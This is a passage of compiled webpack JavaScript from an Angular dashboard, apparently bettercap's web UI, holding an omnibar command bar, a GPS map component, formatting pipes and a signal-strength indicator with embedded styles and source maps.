        }
    };
    OmnibarComponent.prototype.ngOnDestroy = function () {
    };
    OmnibarComponent.prototype.onClearClicked = function () {
        if (confirm("This will clear the records from both the API and the UI, continue?")) {
            this.api.cmd(this.clearCmd);
        }
    };
    OmnibarComponent.prototype.isWifiIface = function (iface) {
        var wif = this.api.session.env.data['wifi.interface'];
        if (wif == '') {
            return iface.name == this.api.session.interface.hostname;
        }
        return iface.name == wif;
    };
    OmnibarComponent.prototype.onSetWifiInterface = function (name) {
        this.api.cmd('set wifi.interface ' + name);
        this.toastr.info("Set wifi.interface to " + name);
    };
    OmnibarComponent.prototype.onModuleToggleClicked = function (mod) {
        this.update();
        var toggle = this.enabled[mod.key] ? 'off' : 'on';
        var selected = $('#wifiiface').val();
        var bar = this;
        var cb = function () {
            bar.enabled[mod.key] = !bar.enabled[mod.key];
            bar.api.cmd(mod.value + ' ' + toggle);
        };
        if (selected && toggle == 'on' && this.withIfaces) {
            this.api.cmd('set wifi.interface ' + selected, true).subscribe(function (val) {
                cb();
            }, function (error) {
                cb();
            }, function () { });
        }
        else {
            cb();
        }
    };
    OmnibarComponent.prototype.searchCommand = function (text$) {
        return text$.pipe(Object(rxjs_operators__WEBPACK_IMPORTED_MODULE_3__["distinctUntilChanged"])(), Object(rxjs_operators__WEBPACK_IMPORTED_MODULE_3__["map"])(function (term) {
            if (term.length < 2)
                return [];
            var lwr = term.toLowerCase();
            if (lwr.indexOf('set ') === 0) {
                var par_1 = lwr.substring(4);
                return params
                    .filter(function (p) { return p.toLowerCase().indexOf(par_1) > -1; })
                    .map(function (p) { return 'set ' + p; });
            }
            return handlers.filter(function (h) { return h.toLowerCase().indexOf(lwr) > -1; });
        }));
    };
    OmnibarComponent.prototype.onCmd = function () {
        var cmd = this.cmd.trim();
        if (cmd.length > 0) {
            this.cmd = '';
            this.api.cmd(cmd);
        }
    };
    OmnibarComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'omnibar',
            template: __webpack_require__(/*! ./omnibar.component.html */ "./src/app/components/omnibar/omnibar.component.html"),
            styles: [__webpack_require__(/*! ./omnibar.component.scss */ "./src/app/components/omnibar/omnibar.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_api_service__WEBPACK_IMPORTED_MODULE_5__["ApiService"], ngx_toastr__WEBPACK_IMPORTED_MODULE_6__["ToastrService"], _angular_router__WEBPACK_IMPORTED_MODULE_2__["Router"]])
    ], OmnibarComponent);
    return OmnibarComponent;
}());



/***/ }),

/***/ "./src/app/components/position/position.component.html":
/*!*************************************************************!*\
  !*** ./src/app/components/position/position.component.html ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div style=\"height:100%\">\r\n\r\n  <table class=\"table table-sm table-dark\">\r\n    <tbody>\r\n      <tr>\r\n        <td with=\"1%\" *ngIf=\"!running\">\r\n          <span class=\"badge badge-danger\">\r\n            Not running\r\n          </span> \r\n        </td>\r\n\r\n        <ng-container *ngIf=\"running\">\r\n          <td with=\"1%\" *ngIf=\"api.session.gps.NumSatellites == 0\">\r\n            <span class=\"badge badge-danger\">\r\n              No satellites\r\n            </span> \r\n          </td>\r\n\r\n          <th with=\"1%\" *ngIf=\"api.session.gps.NumSatellites > 0\">Updated</th>\r\n          <td *ngIf=\"api.session.gps.NumSatellites > 0\">\r\n            {{ api.session.gps.Updated | date:'HH:mm:ss' }} \r\n          </td>\r\n\r\n          <ng-container *ngFor=\"let gps of api.session.gps | keyvalue\">\r\n            <ng-container *ngIf=\"gps.key != 'NumSatellites' && gps.key != 'Updated'\">\r\n              <th with=\"1%\">{{ gps.key }}</th>\r\n              <td>{{ gps.value }}</td>\r\n            </ng-container>\r\n          </ng-container>\r\n        </ng-container>\r\n\r\n      </tr>\r\n    </tbody>\r\n  </table>\r\n\r\n  <div id=\"map\" class=\"map\" [hidden]=\"!running\"></div>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/position/position.component.scss":
/*!*************************************************************!*\
  !*** ./src/app/components/position/position.component.scss ***!
  \*************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "div.map {\n  width: 100%;\n  height: 95%;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9wb3NpdGlvbi9EOlxcYmV0dGVyY2FwXFxtb2R1bGVzXFx1aVxcd2ViLXNyYy9zcmNcXGFwcFxcY29tcG9uZW50c1xccG9zaXRpb25cXHBvc2l0aW9uLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL3Bvc2l0aW9uL3Bvc2l0aW9uLmNvbXBvbmVudC5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBO0VBQ0UsV0FBQTtFQUNBLFdBQUE7QUNDRiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvcG9zaXRpb24vcG9zaXRpb24uY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyJkaXYubWFwIHtcclxuICB3aWR0aDogMTAwJTtcclxuICBoZWlnaHQ6IDk1JTtcclxufVxyXG4vKiMgc291cmNlTWFwcGluZ1VSTD1kYXRhOmFwcGxpY2F0aW9uL2pzb247YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk5VmMyVnljeTlsZG1sc2MyOWphMlYwTDBKaGFHRnRkWFF2VEdGaUwySmxkSFJsY21OaGNDOTFhUzl6Y21NdllYQndMMk52YlhCdmJtVnVkSE12Y0c5emFYUnBiMjR2Y0c5emFYUnBiMjR1WTI5dGNHOXVaVzUwTG5OamMzTWlMQ0p6Y21NdllYQndMMk52YlhCdmJtVnVkSE12Y0c5emFYUnBiMjR2Y0c5emFYUnBiMjR1WTI5dGNHOXVaVzUwTG5OamMzTWlYU3dpYm1GdFpYTWlPbHRkTENKdFlYQndhVzVuY3lJNklrRkJRVUU3UlVGRFNTeFhRVUZCTzBWQlEwRXNWMEZCUVR0QlEwTktJaXdpWm1sc1pTSTZJbk55WXk5aGNIQXZZMjl0Y0c5dVpXNTBjeTl3YjNOcGRHbHZiaTl3YjNOcGRHbHZiaTVqYjIxd2IyNWxiblF1YzJOemN5SXNJbk52ZFhKalpYTkRiMjUwWlc1MElqcGJJbVJwZGk1dFlYQWdlMXh1SUNBZ0lIZHBaSFJvT2lBeE1EQWxPMXh1SUNBZ0lHaGxhV2RvZERvZ09UVWxPMXh1ZlZ4dUlpd2laR2wyTG0xaGNDQjdYRzRnSUhkcFpIUm9PaUF4TURBbE8xeHVJQ0JvWldsbmFIUTZJRGsxSlR0Y2JuMGlYWDA9ICovIiwiZGl2Lm1hcCB7XG4gIHdpZHRoOiAxMDAlO1xuICBoZWlnaHQ6IDk1JTtcbn1cblxuIl19 */"

/***/ }),

/***/ "./src/app/components/position/position.component.ts":
/*!***********************************************************!*\
  !*** ./src/app/components/position/position.component.ts ***!
  \***********************************************************/
/*! exports provided: PositionComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "PositionComponent", function() { return PositionComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");




var PositionComponent = /** @class */ (function () {
    function PositionComponent(api, omnibar) {
        this.api = api;
        this.omnibar = omnibar;
        this.running = false;
        this.subscriptions = [];
        this.update();
    }
    PositionComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.subscriptions = [
            this.api.onNewData.subscribe(function (session) {
                _this.update();
            })
        ];
        this.map = new ol.Map({
            target: 'map',
            layers: [
                new ol.layer.Tile({
                    source: new ol.source.OSM()
                })
            ],
            view: new ol.View({
                center: ol.proj.fromLonLat([this.api.session.gps.Longitude, this.api.session.gps.Latitude]),
                zoom: 18
            })
        });
        this.addMarker(this.api.session.gps.Latitude, this.api.session.gps.Longitude);
    };
    PositionComponent.prototype.ngOnDestroy = function () {
        for (var i = 0; i < this.subscriptions.length; i++) {
            this.subscriptions[i].unsubscribe();
        }
        this.subscriptions = [];
    };
    PositionComponent.prototype.addMarker = function (lat, lng) {
        var iconMarkerStyle = new ol.style.Style({
            image: new ol.style.Icon({
                opacity: 1.0,
                scale: 0.1,
                src: '/assets/images/logo.png'
            })
        });
        var vectorLayer = new ol.layer.Vector({
            source: new ol.source.Vector({
                features: [new ol.Feature({
                        geometry: new ol.geom.Point(ol.proj.transform([lng, lat], 'EPSG:4326', 'EPSG:3857')),
                    })]
            }),
            style: iconMarkerStyle
        });
        if (this.prevMarker) {
            this.map.removeLayer(this.prevMarker);
        }
        this.map.addLayer(vectorLayer);
        this.prevMarker = vectorLayer;
    };
    /*
    https://www.maps.ie/map-my-route/

    idx: number = 0;
    steps: any = [
        [40.861793161679294,-73.04730981588365],[40.861793,-73.047311],[40.862143,-73.04736],[40.862143,-73.04736],[40.862492,-73.047415],[40.862492,-73.047415],[40.862842,-73.047465],[40.862842,-73.047465],[40.863002,-73.047493],[40.863002,-73.047493],[40.863337,-73.04756],[40.863337,-73.04756],[40.863593,-73.047618],[40.863593,-73.047618],[40.863881,-73.047683],[40.863891,-73.047619],[40.863891,-73.047619],[40.863881,-73.047683],[40.864028,-73.047655],[40.86417,-73.047699],[40.86417,-73.047699],[40.86441,-73.047774],[40.864478,-73.04785],[40.864477,-73.04775],[40.864477,-73.04775],[40.864478,-73.04785],[40.864809,-73.047897],[40.864809,-73.047897],[40.865154,-73.047946],[40.865154,-73.047946],[40.865536,-73.048015],[40.865536,-73.048015],[40.865798,-73.048062],[40.865808,-73.047966],[40.865808,-73.047966],[40.865851,-73.047547],[40.865851,-73.047547],[40.865907,-73.047013],[40.865907,-73.047013],[40.865959,-73.046432],[40.865959,-73.046432],[40.86598,-73.046222],[40.866253,-73.046266],[40.866253,-73.046266],[40.866527,-73.046309],[40.866527,-73.046309],[40.866741,-73.046424],[40.866775,-73.046513],[40.866771,-73.046557],[40.866771,-73.046557],[40.866715,-73.047177],[40.866715,-73.047177],[40.866682,-73.047523],[40.866682,-73.047523],[40.86666,-73.0476],[40.866528,-73.047892],[40.866528,-73.047892],[40.866477,-73.048318],[40.866477,-73.048318],[40.86644,-73.048698],[40.86644,-73.048698],[40.866401,-73.0491],[40.866401,-73.0491],[40.866349,-73.049643],[40.866349,-73.049643],[40.86633,-73.049841],[40.866261,-73.049828],[40.866261,-73.049828],[40.866151,-73.049807],[40.866151,-73.049807],[40.865965,-73.049772],[40.865965,-73.049772],[40.865747,-73.04973],[40.865747,-73.04973],[40.865402,-73.049664],[40.865402,-73.049664],[40.865034,-73.049664],[40.865034,-73.049664],[40.865005,-73.049665],[40.864982,-73.049925],[40.864982,-73.049925],[40.864939,-73.050328],[40.864939,-73.050328],[40.864922,-73.050414],[40.864824,-73.050632],[40.864723,-73.05079],[40.864723,-73.05079],[40.864586,-73.051003],[40.864586,-73.051003],[40.86468,-73.050856],[40.864367,-73.050821],[40.864367,-73.050821],[40.86468,-73.050856],[40.864824,-73.050632],[40.864113,-73.050546],[40.864113,-73.050546],[40.864005,-73.050533],[40.864005,-73.050533],[40.864005,-73.050533]
    ];
    */
    PositionComponent.prototype.update = function () {
        this.running = this.api.module('gps').running;
        if (this.map) {
            /*
            let step = this.steps[this.idx++ % this.steps.length];
            this.api.session.gps.Longitude = step[1];
            this.api.session.gps.Latitude = step[0];
            */
            this.addMarker(this.api.session.gps.Latitude, this.api.session.gps.Longitude);
            var view = this.map.getView();
            view.setCenter(ol.proj.fromLonLat([this.api.session.gps.Longitude, this.api.session.gps.Latitude]));
        }
    };
    PositionComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-position',
            template: __webpack_require__(/*! ./position.component.html */ "./src/app/components/position/position.component.html"),
            styles: [__webpack_require__(/*! ./position.component.scss */ "./src/app/components/position/position.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_2__["ApiService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_3__["OmniBarService"]])
    ], PositionComponent);
    return PositionComponent;
}());



/***/ }),

/***/ "./src/app/components/rectime.pipe.ts":
/*!********************************************!*\
  !*** ./src/app/components/rectime.pipe.ts ***!
  \********************************************/
/*! exports provided: RecTimePipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "RecTimePipe", function() { return RecTimePipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var RecTimePipe = /** @class */ (function () {
    function RecTimePipe() {
    }
    // https://www.tutorialspoint.com/How-to-convert-seconds-to-HH-MM-SS-with-JavaScript
    RecTimePipe.prototype.transform = function (sec) {
        if (sec === void 0) { sec = 0; }
        var hrs = Math.floor(sec / 3600);
        var min = Math.floor((sec - (hrs * 3600)) / 60);
        var seconds = sec - (hrs * 3600) - (min * 60);
        seconds = Math.round(seconds * 100) / 100;
        var result = String(hrs < 10 ? "0" + hrs : hrs);
        result += ":" + (min < 10 ? "0" + min : min);
        result += ":" + (seconds < 10 ? "0" + seconds : seconds);
        return result;
    };
    RecTimePipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'rectime' })
    ], RecTimePipe);
    return RecTimePipe;
}());



/***/ }),

/***/ "./src/app/components/search.pipe.ts":
/*!*******************************************!*\
  !*** ./src/app/components/search.pipe.ts ***!
  \*******************************************/
/*! exports provided: SearchPipe */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SearchPipe", function() { return SearchPipe; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var SearchPipe = /** @class */ (function () {
    function SearchPipe() {
    }
    SearchPipe.prototype.transform = function (values, term) {
        return values.filter(function (x) {
            if (term.length < 3)
                return true;
            term = term.toLowerCase();
            for (var field in x) {
                var val = JSON.stringify(x[field]);
                if (val.toLowerCase().includes(term)) {
                    return true;
                }
            }
            return false;
        });
    };
    SearchPipe = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Pipe"])({ name: 'search' })
    ], SearchPipe);
    return SearchPipe;
}());



/***/ }),

/***/ "./src/app/components/signal-indicator/signal-indicator.component.html":
/*!*****************************************************************************!*\
  !*** ./src/app/components/signal-indicator/signal-indicator.component.html ***!
  \*****************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = "<div class=\"signal-indicator--wrapper\" placement=\"right\" ngbTooltip=\"{{ signalstrength + ' dBm' }}\" [ngClass]=\"{\r\n 'step__1': signal === 1,\r\n 'step__2': signal === 2,\r\n 'step__3': signal === 3,\r\n 'step__4': signal === 4\r\n }\">\r\n  <span class=\"signal-indicator--step signal-indicator__step1\" [class.currentStep]=\"signal >= 1\"></span>\r\n  <span class=\"signal-indicator--step signal-indicator__step2\" [class.currentStep]=\"signal >= 2\"></span>\r\n  <span class=\"signal-indicator--step signal-indicator__step3\" [class.currentStep]=\"signal >= 3\"></span>\r\n  <span class=\"signal-indicator--step signal-indicator__step4\" [class.currentStep]=\"signal === 4\"></span>\r\n</div>\r\n"

/***/ }),

/***/ "./src/app/components/signal-indicator/signal-indicator.component.scss":
/*!*****************************************************************************!*\
  !*** ./src/app/components/signal-indicator/signal-indicator.component.scss ***!
  \*****************************************************************************/
/*! no static exports found */
/***/ (function(module, exports) {

module.exports = ".signal-indicator--wrapper {\n  width: 30px;\n  display: table-cell;\n}\n\n.signal-indicator--wrapper:after {\n  content: \"\";\n  display: table;\n  clear: both;\n}\n\n.signal-indicator--wrapper .signal-indicator--step {\n  display: inline-block;\n  background-color: #32383e;\n  width: 5px;\n  transition: height 0.2s ease-in-out;\n  margin-right: 3px;\n  margin-bottom: 4px;\n  vertical-align: bottom;\n}\n\n.signal-indicator--wrapper .signal-indicator--step:last-child {\n  margin-right: 0;\n}\n\n.signal-indicator--wrapper .signal-indicator--step.signal-indicator__step1 {\n  height: 2px;\n}\n\n.signal-indicator--wrapper .signal-indicator--step.signal-indicator__step2 {\n  height: 5px;\n}\n\n.signal-indicator--wrapper .signal-indicator--step.signal-indicator__step3 {\n  height: 10px;\n}\n\n.signal-indicator--wrapper .signal-indicator--step.signal-indicator__step4 {\n  height: 15px;\n}\n\n.signal-indicator--wrapper.step__1 .currentStep {\n  background-color: red;\n}\n\n.signal-indicator--wrapper.step__2 .currentStep {\n  background-color: yellow;\n}\n\n.signal-indicator--wrapper.step__3 .currentStep {\n  background-color: yellowgreen;\n}\n\n.signal-indicator--wrapper.step__4 .currentStep {\n  background-color: green;\n}\n\n\n/*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9zaWduYWwtaW5kaWNhdG9yL0Q6XFxiZXR0ZXJjYXBcXG1vZHVsZXNcXHVpXFx3ZWItc3JjL3NyY1xcYXBwXFxjb21wb25lbnRzXFxzaWduYWwtaW5kaWNhdG9yXFxzaWduYWwtaW5kaWNhdG9yLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL3NpZ25hbC1pbmRpY2F0b3Ivc2lnbmFsLWluZGljYXRvci5jb21wb25lbnQuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQTtFQUNFLFdBQUE7RUFDQSxtQkFBQTtBQ0NGOztBRENBO0VBQ0UsV0FBQTtFQUNBLGNBQUE7RUFDQSxXQUFBO0FDRUY7O0FEQUE7RUFDRSxxQkFBQTtFQUNBLHlCQUFBO0VBQ0EsVUFBQTtFQUNBLG1DQUFBO0VBQ0EsaUJBQUE7RUFDQSxrQkFBQTtFQUNBLHNCQUFBO0FDR0Y7O0FEREE7RUFDRSxlQUFBO0FDSUY7O0FERkE7RUFDRSxXQUFBO0FDS0Y7O0FESEE7RUFDRSxXQUFBO0FDTUY7O0FESkE7RUFDRSxZQUFBO0FDT0Y7O0FETEE7RUFDRSxZQUFBO0FDUUY7O0FETkE7RUFDRSxxQkFBQTtBQ1NGOztBRFBBO0VBQ0Usd0JBQUE7QUNVRjs7QURSQTtFQUNFLDZCQUFBO0FDV0Y7O0FEVEE7RUFDRSx1QkFBQTtBQ1lGIiwiZmlsZSI6InNyYy9hcHAvY29tcG9uZW50cy9zaWduYWwtaW5kaWNhdG9yL3NpZ25hbC1pbmRpY2F0b3IuY29tcG9uZW50LnNjc3MiLCJzb3VyY2VzQ29udGVudCI6WyIuc2lnbmFsLWluZGljYXRvci0td3JhcHBlciB7XHJcbiAgd2lkdGg6IDMwcHg7XHJcbiAgZGlzcGxheTogdGFibGUtY2VsbDtcclxufVxyXG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlcjphZnRlciB7XHJcbiAgY29udGVudDogXCJcIjtcclxuICBkaXNwbGF5OiB0YWJsZTtcclxuICBjbGVhcjogYm90aDtcclxufVxyXG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlciAuc2lnbmFsLWluZGljYXRvci0tc3RlcCB7XHJcbiAgZGlzcGxheTogaW5saW5lLWJsb2NrO1xyXG4gIGJhY2tncm91bmQtY29sb3I6ICMzMjM4M2U7XHJcbiAgd2lkdGg6IDVweDtcclxuICB0cmFuc2l0aW9uOiBoZWlnaHQgMC4ycyBlYXNlLWluLW91dDtcclxuICBtYXJnaW4tcmlnaHQ6IDNweDtcclxuICBtYXJnaW4tYm90dG9tOiA0cHg7XHJcbiAgdmVydGljYWwtYWxpZ246IGJvdHRvbTtcclxufVxyXG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlciAuc2lnbmFsLWluZGljYXRvci0tc3RlcDpsYXN0LWNoaWxkIHtcclxuICBtYXJnaW4tcmlnaHQ6IDA7XHJcbn1cclxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIgLnNpZ25hbC1pbmRpY2F0b3ItLXN0ZXAuc2lnbmFsLWluZGljYXRvcl9fc3RlcDEge1xyXG4gIGhlaWdodDogMnB4O1xyXG59XHJcbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyIC5zaWduYWwtaW5kaWNhdG9yLS1zdGVwLnNpZ25hbC1pbmRpY2F0b3JfX3N0ZXAyIHtcclxuICBoZWlnaHQ6IDVweDtcclxufVxyXG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlciAuc2lnbmFsLWluZGljYXRvci0tc3RlcC5zaWduYWwtaW5kaWNhdG9yX19zdGVwMyB7XHJcbiAgaGVpZ2h0OiAxMHB4O1xyXG59XHJcbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyIC5zaWduYWwtaW5kaWNhdG9yLS1zdGVwLnNpZ25hbC1pbmRpY2F0b3JfX3N0ZXA0IHtcclxuICBoZWlnaHQ6IDE1cHg7XHJcbn1cclxuLnNpZ25hbC1pbmRpY2F0b3ItLXdyYXBwZXIuc3RlcF9fMSAuY3VycmVudFN0ZXAge1xyXG4gIGJhY2tncm91bmQtY29sb3I6IHJlZDtcclxufVxyXG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlci5zdGVwX18yIC5jdXJyZW50U3RlcCB7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogeWVsbG93O1xyXG59XHJcbi5zaWduYWwtaW5kaWNhdG9yLS13cmFwcGVyLnN0ZXBfXzMgLmN1cnJlbnRTdGVwIHtcclxuICBiYWNrZ3JvdW5kLWNvbG9yOiB5ZWxsb3dncmVlbjtcclxufVxyXG4uc2lnbmFsLWluZGljYXRvci0td3JhcHBlci5zdGVwX180IC5jdXJyZW50U3RlcCB7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogZ3JlZW47XHJcbn1cclxuLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2Jhc2U2NCxleUoyWlhKemFXOXVJam96TENKemIzVnlZMlZ6SWpwYklpOVZjMlZ5Y3k5bGRtbHNjMjlqYTJWMEwwSmhhR0Z0ZFhRdlRHRmlMMkpsZEhSbGNtTmhjQzkxYVM5emNtTXZZWEJ3TDJOdmJYQnZibVZ1ZEhNdmMybG5ibUZzTFdsdVpHbGpZWFJ2Y2k5emFXZHVZV3d0YVc1a2FXTmhkRzl5TG1OdmJYQnZibVZ1ZEM1elkzTnpJaXdpYzNKakwyRndjQzlqYjIxd2IyNWxiblJ6TDNOcFoyNWhiQzFwYm1ScFkyRjBiM0l2YzJsbmJtRnNMV2x1WkdsallYUnZjaTVqYjIxd2IyNWxiblF1YzJOemN5SmRMQ0p1WVcxbGN5STZXMTBzSW0xaGNIQnBibWR6SWpvaVFVRkJRVHRGUVUxRkxGZEJRVUU3UlVGRFFTeHRRa0ZCUVR0QlEwcEdPMEZFUmtVN1JVRkRSU3hYUVVGQk8wVkJRMEVzWTBGQlFUdEZRVU5CTEZkQlFVRTdRVU5KU2p0QlJFRkZPMFZCUTBVc2NVSkJRVUU3UlVGRFFTeDVRa0ZCUVR0RlFVTkJMRlZCUVVFN1JVRkRRU3h0UTBGQlFUdEZRVU5CTEdsQ1FVRkJPMFZCUTBFc2EwSkJRVUU3UlVGRFFTeHpRa0ZCUVR0QlEwVktPMEZFUkVrN1JVRkRSU3hsUVVGQk8wRkRSMDQ3UVVSRVNUdEZRVU5GTEZkQlFVRTdRVU5IVGp0QlJFUkpPMFZCUTBVc1YwRkJRVHRCUTBkT08wRkVSRWs3UlVGRFJTeFpRVUZCTzBGRFIwNDdRVVJFU1R0RlFVTkZMRmxCUVVFN1FVTkhUanRCUkVOSk8wVkJRMFVzY1VKQlFVRTdRVU5EVGp0QlJFZEpPMFZCUTBVc2QwSkJRVUU3UVVORVRqdEJSRXRKTzBWQlEwVXNOa0pCUVVFN1FVTklUanRCUkU5Sk8wVkJRMFVzZFVKQlFVRTdRVU5NVGlJc0ltWnBiR1VpT2lKemNtTXZZWEJ3TDJOdmJYQnZibVZ1ZEhNdmMybG5ibUZzTFdsdVpHbGpZWFJ2Y2k5emFXZHVZV3d0YVc1a2FXTmhkRzl5TG1OdmJYQnZibVZ1ZEM1elkzTnpJaXdpYzI5MWNtTmxjME52Ym5SbGJuUWlPbHNpTG5OcFoyNWhiQzFwYm1ScFkyRjBiM0l0TFhkeVlYQndaWElnZTF4dUlDQW1PbUZtZEdWeUlIdGNiaUFnSUNCamIyNTBaVzUwT2lBbkp6dGNiaUFnSUNCa2FYTndiR0Y1T25SaFlteGxPMXh1SUNBZ0lHTnNaV0Z5T21KdmRHZzdYRzRnSUgxY2JpQWdkMmxrZEdnNk16QndlRHRjYmlBZ1pHbHpjR3hoZVRwMFlXSnNaUzFqWld4c08xeHVJQ0F1YzJsbmJtRnNMV2x1WkdsallYUnZjaTB0YzNSbGNDQjdYRzRnSUNBZ1pHbHpjR3hoZVRwcGJteHBibVV0WW14dlkyczdYRzRnSUNBZ1ltRmphMmR5YjNWdVpDMWpiMnh2Y2pvak16SXpPRE5sTzF4dUlDQWdJSGRwWkhSb09qVndlRHRjYmlBZ0lDQjBjbUZ1YzJsMGFXOXVPaUJvWldsbmFIUWdMakp6SUdWaGMyVXRhVzR0YjNWME8xeHVJQ0FnSUcxaGNtZHBiaTF5YVdkb2REb3pjSGc3WEc0Z0lDQWdiV0Z5WjJsdUxXSnZkSFJ2YlRvZ05IQjRPMXh1SUNBZ0lIWmxjblJwWTJGc0xXRnNhV2R1T2lCaWIzUjBiMjA3WEc0Z0lDQWdKanBzWVhOMExXTm9hV3hrSUh0Y2JpQWdJQ0FnSUcxaGNtZHBiaTF5YVdkb2REb3dPMXh1SUNBZ0lIMWNiaUFnSUNBbUxuTnBaMjVoYkMxcGJtUnBZMkYwYjNKZlgzTjBaWEF4ZTF4dUlDQWdJQ0FnYUdWcFoyaDBPakp3ZUR0Y2JpQWdJQ0I5WEc0Z0lDQWdKaTV6YVdkdVlXd3RhVzVrYVdOaGRHOXlYMTl6ZEdWd01udGNiaUFnSUNBZ0lHaGxhV2RvZERvMWNIZzdYRzRnSUNBZ2ZWeHVJQ0FnSUNZdWMybG5ibUZzTFdsdVpHbGpZWFJ2Y2w5ZmMzUmxjRE43WEc0Z0lDQWdJQ0JvWldsbmFIUTZNVEJ3ZUR0Y2JpQWdJQ0I5WEc0Z0lDQWdKaTV6YVdkdVlXd3RhVzVrYVdOaGRHOXlYMTl6ZEdWd05IdGNiaUFnSUNBZ0lHaGxhV2RvZERveE5YQjRPMXh1SUNBZ0lIMWNiaUFnZlZ4dUlDQW1Mbk4wWlhCZlh6RjdYRzRnSUNBZ0xtTjFjbkpsYm5SVGRHVndJSHRjYmlBZ0lDQWdJR0poWTJ0bmNtOTFibVF0WTI5c2IzSTZjbVZrTzF4dUlDQWdJSDFjYmlBZ2ZWeHVJQ0FtTG5OMFpYQmZYeko3WEc0Z0lDQWdMbU4xY25KbGJuUlRkR1Z3SUh0Y2JpQWdJQ0FnSUdKaFkydG5jbTkxYm1RdFkyOXNiM0k2ZVdWc2JHOTNPMXh1SUNBZ0lIMWNiaUFnZlZ4dUlDQW1Mbk4wWlhCZlh6TjdYRzRnSUNBZ0xtTjFjbkpsYm5SVGRHVndJSHRjYmlBZ0lDQWdJR0poWTJ0bmNtOTFibVF0WTI5c2IzSTZlV1ZzYkc5M1ozSmxaVzQ3WEc0Z0lDQWdmVnh1SUNCOVhHNGdJQ1l1YzNSbGNGOWZOSHRjYmlBZ0lDQXVZM1Z5Y21WdWRGTjBaWEFnZTF4dUlDQWdJQ0FnWW1GamEyZHliM1Z1WkMxamIyeHZjanBuY21WbGJqdGNiaUFnSUNCOVhHNGdJSDFjYm4xY2JpSXNJaTV6YVdkdVlXd3RhVzVrYVdOaGRHOXlMUzEzY21Gd2NHVnlJSHRjYmlBZ2QybGtkR2c2SURNd2NIZzdYRzRnSUdScGMzQnNZWGs2SUhSaFlteGxMV05sYkd3N1hHNTlYRzR1YzJsbmJtRnNMV2x1WkdsallYUnZjaTB0ZDNKaGNIQmxjanBoWm5SbGNpQjdYRzRnSUdOdm